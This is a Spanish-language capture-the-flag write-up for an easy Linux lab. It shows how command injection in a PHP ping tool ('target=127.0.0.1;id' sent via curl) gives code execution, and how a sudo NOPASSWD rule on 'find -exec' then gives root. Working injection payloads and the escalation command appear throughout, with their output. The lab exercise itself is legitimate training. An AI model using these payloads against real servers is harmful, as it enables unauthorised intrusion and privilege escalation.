# Identity — Writeup

| Campo       | Detalle                        |
|-------------|--------------------------------|
| Plataforma  | Whoami-Labs                    |
| Lab         | Identity (Junior Checklist #1) |
| Dificultad  | Fácil ★☆☆☆☆☆☆☆               |
| Puntuación  | 1 XP                           |
| OS          | Linux (Ubuntu)                 |
| Fecha       | 2026-04-26                     |
| Autor       | @TU_USUARIO                    |

---

## Resumen

Máquina Linux con un servicio web Apache que expone una herramienta de diagnóstico interno vulnerable a **Command Injection**. A través de esta vulnerabilidad se obtiene ejecución remota de comandos como el usuario `web-admin`. La escalada a root se logra abusando de un permiso `sudo NOPASSWD` sobre el binario `find`, utilizando su parámetro `-exec` para ejecutar comandos como root.

**Vector principal:** Command Injection → sudo find (GTFOBins)

---

## Reconocimiento

### Escaneo de puertos con Nmap

\`\`\`bash
nmap -sC -sV -p- 172.17.0.2 -oN evidence/nmap/initial_scan.txt
\`\`\`

**Resultado:**

\`\`\`
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
\`\`\`

Solo el puerto 80 expuesto. Toda la superficie de ataque es web.

---

### Enumeración web con Gobuster

\`\`\`bash
gobuster dir \
  -u http://172.17.0.2 \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,html,txt,bak \
  -o evidence/nmap/gobuster.txt
\`\`\`

**Resultado relevante:**

\`\`\`
index.html  (Status: 200) [Size: 10671]  → Página por defecto Apache
index.php   (Status: 200) [Size: 1266]   → Aplicación PHP activa
\`\`\`

---

## Explotación — Command Injection

\`index.php\` expone una herramienta de diagnóstico interno que acepta una dirección IP y ejecuta \`ping\` en el servidor sin sanitizar la entrada del usuario.

**Verificación de la vulnerabilidad:**

\`\`\`bash
curl -X POST http://172.17.0.2/index.php -d "target=127.0.0.1;id"
\`\`\`

**Respuesta:**

\`\`\`
uid=1000(web-admin) gid=1000(web-admin) groups=1000(web-admin)
\`\`\`

El punto y coma \`;\` permite encadenar comandos arbitrarios. El servidor los ejecuta en el contexto del usuario \`web-admin\`.

**Lectura de la flag de usuario:**

\`\`\`bash
curl -X POST http://172.17.0.2/index.php -d "target=127.0.0.1;cat /home/web-admin/user.txt"
\`\`\`

**Resultado:**

\`\`\`
Identity{3num34t1on_1s_th3_k3y}
\`\`\`

---

## Escalada de privilegios — sudo find (GTFOBins)

Enumeración de permisos sudo del usuario \`web-admin\`:

\`\`\`bash
curl -X POST http://172.17.0.2/index.php -d "target=127.0.0.1;sudo -l"
\`\`\`

**Resultado:**

\`\`\`
User web-admin may run the following commands on ed1ed7520f84:
    (ALL) NOPASSWD: /usr/bin/find
\`\`\`

\`web-admin\` puede ejecutar \`find\` como root sin contraseña. El binario \`find\` permite ejecutar comandos arbitrarios mediante el parámetro \`-exec\`, lo que permite escalar privilegios directamente sin necesidad de ninguna contraseña.

**Técnica (GTFOBins — find):**

\`\`\`bash
curl -X POST http://172.17.0.2/index.php \
  -d "target=127.0.0.1;sudo find /root -name flag.txt -exec cat {} \;"
\`\`\`

**Resultado:**

\`\`\`
Identity{p0w3r_0f_th3_checklist}
\`\`\`

---

## Flags

| Tipo    | Flag                                |
|---------|-------------------------------------|
| Usuario | \`Identity{3num34t1on_1s_th3_k3y}\`  |
| Root    | \`Identity{p0w3r_0f_th3_checklist}\` |

---

## Diagrama del ataque

\`\`\`
[Atacante]
    │
    │  POST target=127.0.0.1;id
    ▼
[index.php]  ←── Command Injection (sin sanitización)
    │
    │  Ejecuta como web-admin
    ▼
[web-admin]
    │
    │  sudo find -exec cat /root/flag.txt
    ▼
[root]  ←── sudo NOPASSWD /usr/bin/find (GTFOBins)
    │
    ▼
FLAG obtenida
\`\`\`

---

## Lecciones aprendidas

- La enumeración de directorios con Gobuster reveló \`index.php\` que no era visible en la raíz del servidor.
- Una herramienta de diagnóstico interno sin sanitización de entrada es suficiente para obtener RCE completo.
- El operador \`;\` en bash permite encadenar comandos independientemente del resultado del anterior.
- El permiso \`sudo NOPASSWD\` sobre binarios como \`find\` es una escalada trivial documentada en GTFOBins.
- Siempre revisar \`sudo -l\` como primer paso en la enumeración de escalada de privilegios.

---

## Referencias

- [GTFOBins - find](https://gtfobins.github.io/gtfobins/find/)
- [OWASP - Command Injection](https://owasp.org/www-community/attacks/Command_Injection)
- [HackTricks - Command Injection](https://book.hacktricks.xyz/pentesting-web/command-injection)
